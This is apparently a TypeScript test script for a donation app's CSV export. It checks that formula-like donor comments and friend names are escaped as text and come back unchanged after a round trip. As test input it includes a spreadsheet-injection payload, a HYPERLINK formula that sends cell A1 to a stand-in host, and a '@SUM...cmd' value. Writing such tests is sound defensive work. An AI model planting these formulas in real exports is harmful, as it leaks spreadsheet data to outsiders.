import Papa from 'papaparse';
import { manualRowsToCSVString, rawDonationsToManualRows } from '../../src/utils/csvExporter';
import { rowsToRawDonations } from '../../src/utils/csvParser';
import { friendsToCSV } from '../../src/utils/friendJars';
import { asTextCell, fromTextCell } from '../../src/utils/csvCell';
import type { RawDonation } from '../../src/types';

const check = (label: string, ok: boolean) => {
  console.log(`${ok ? 'PASS' : 'FAIL'}  ${label}`);
  if (!ok) process.exitCode = 1;
};

// a donor's comment and a friend's jar title are written by strangers
const evil = '=HYPERLINK("https://example.invalid/?d="&A1,"Дякую")';
const raw: RawDonation[] = [
  { date: '01.07.2026 12:26', category: 'За посиланням', amount: '100.00', currency: 'UAH', additionalInfo: 'Від: Тестовий Донатер', comment: evil, balance: '150.00', balanceCurrency: 'UAH' },
  { date: '01.07.2026 11:08', category: 'За посиланням', amount: '50.00', currency: 'UAH', additionalInfo: 'Від: Інший Донатер', comment: '-слава ЗСУ', balance: '50.00', balanceCurrency: 'UAH' },
];
const csv = manualRowsToCSVString(rawDonationsToManualRows(raw));
const cells = Papa.parse<string[]>(csv, { skipEmptyLines: true }).data.flat();
check('export: no cell starts like a formula', cells.every((c) => !/^[=+@\t\r]/.test(c) && !/^-[^\d]/.test(c)));
const back = rowsToRawDonations(Papa.parse<Record<string, string>>(csv, { header: true, skipEmptyLines: true }).data);
check('round trip: the comment comes back as it was', back.some((r) => r.comment === evil) && back.some((r) => r.comment === '-слава ЗСУ'));
check('plain text untouched', asTextCell('Дякую!') === 'Дякую!' && fromTextCell("'просто апостроф") === "'просто апостроф");

const friends = friendsToCSV([{ id: 'f', name: '@SUM(1+1)*cmd', raised: 10 }]);
check('friends export: the name is text', friends.includes(`"'@SUM(1+1)*cmd"`));
